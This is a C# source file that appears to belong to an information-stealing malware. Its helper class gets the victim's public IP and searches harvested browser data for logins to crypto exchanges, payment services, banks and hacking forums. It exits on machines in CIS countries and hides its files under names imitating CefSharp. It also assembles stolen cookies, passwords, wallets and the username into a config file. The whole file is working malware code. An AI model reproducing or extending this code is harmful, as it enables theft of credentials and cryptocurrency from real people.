using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Net;
using System.Reflection;
using System.Text;

namespace SHARP
{
    class Help
    {
        public static readonly string DesktopPath = Environment.GetFolderPath(Environment.SpecialFolder.Desktop); // Рабочий стол
        public static readonly string LocalData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData); // AppData\Local
        public static readonly string System = Environment.GetFolderPath(Environment.SpecialFolder.System); // System32
        public static readonly string AppData = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData); // %appdata%
        public static readonly string CommonData = Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData); // C:\ProgramData
        public static readonly string MyDocuments = Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments); // Документы
        public static readonly string UserProfile = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile); // C:\Users\admin
        public static readonly string ExploitName = Assembly.GetExecutingAssembly().Location;
        public static readonly string ExploitDirectory = Path.GetDirectoryName(ExploitName);
        public static string TGdownload = $"C:\\Users\\{Environment.UserName}\\Downloads\\Telegram Desktop";
        public static string Downloads = $"C:\\Users\\{Environment.UserName}\\Downloads";

        public static string date = DateTime.Now.ToString("MM/dd/yyyy h:mm");

        public static string ExploitDir = LocalData + "\\" + "SCef.WindowsAdapter";

        public static string dir = LocalData + "\\" + "CefSharp.BrowsersSubprocess";

        public static string IP = new WebClient().DownloadString("https://api.ipify.org/");

        public static string GetDomainDetect(string Browser)
        {
            try
            {
                string[] for_search = { "cryptonator.com", "payeer.com", "lolz.guru", "wwh-club.net", "xss.is", "bhf.io", "btc.com", "minergate.com", "blockchain.com", "github.com", "coinbase.com", "paypal.com", "zelenka.guru", "lolz.live", "binance.com", "breachforums.st", "youtube.com", "sberbank.com", "sber.ru" };

                var di = new DirectoryInfo(Browser);
                var files = di.GetFiles("*.txt", SearchOption.TopDirectoryOnly);
                var lines_input = new List<string>();
                foreach (var fl in files)
                {
                    lines_input.AddRange(File.ReadAllLines(fl.FullName, Encoding.UTF8));
                }

                HashSet<string> all_words = new HashSet<string>();


                foreach (var line in lines_input)
                {
                    var from_line = line.Split().Select(w => w.Trim()).Where(w => w != "").Select(w => w.ToLower()).ToList();
                    foreach (var fl in from_line)
                    {
                        if (!all_words.Contains(fl))
                            all_words.Add(fl);
                    }
                }

                HashSet<string> found = new HashSet<string>();

                foreach (var fs in for_search)
                {
                    foreach (var h in all_words)
                    {
                        if (h.Contains(fs))
                        {
                            if (!found.Contains(fs))
                                found.Add(fs);
                        }
                    }
                }
                string result;
                return result = string.Join(", ", found);


            }
            catch (Exception e)
            {

                return "";
            }
        }

        public static bool CheckSUB(DateTime ConfigDate, DateTime TargetDate)
        {
            return TargetDate < ConfigDate;
        }

        private static void unSNG()
        {
            string c = Counting.country;
            if (c == "Russia" || c == "Belarus" || c == "Ukraine" || c == "Moldova" || c == "Kazakhstan" || c == "Kyrgyzstan" || c == "Uzbekistan" || c == "Armenia" || c == "Azerbaijan" || c == "Tadjikistan" || c == "Turkmenistan")
            {
                Environment.Exit(0);
            }
        }


        public static void CheckS()
        {
            if (File.Exists(LocalData + "\\CefSharpese\\CefSharp_BrowserSubprocess.dat"))
            {
                Environment.Exit(0);
            }
        }


        public static void Start() 
        {
            CheckS();
            Directory.CreateDirectory(LocalData + "\\CefSharp");
            string FilePath = LocalData + "\\CefSharp\\CefSharp_BrowserSubprocess.dat";
            File.WriteAllText(FilePath, "-20a");
        }


        public static void Stop() 
        {
            string pathD = LocalData + "\\CefSharp";
            Directory.Delete(pathD + "\\", true);
        }


        public static void checkSNG()
        {
            if (Config.antiSNG)
            {
                unSNG();
            }
            else { return; }
        }


        public static void GetConfigData()
        {
            string json_data = $@"{{
            ""ip"": ""{Help.IP}"",
            ""country"": ""{Counting.country}"",
            ""cookies"": {Counting.Cookies},
""passwords"": {Counting.Passwords},
""wallets"":{Counting.Wallets},
""name"":""{Environment.UserName}""
        }}";

            File.WriteAllText(Help.ExploitDir + "\\config.json", json_data);
        }
    }
}
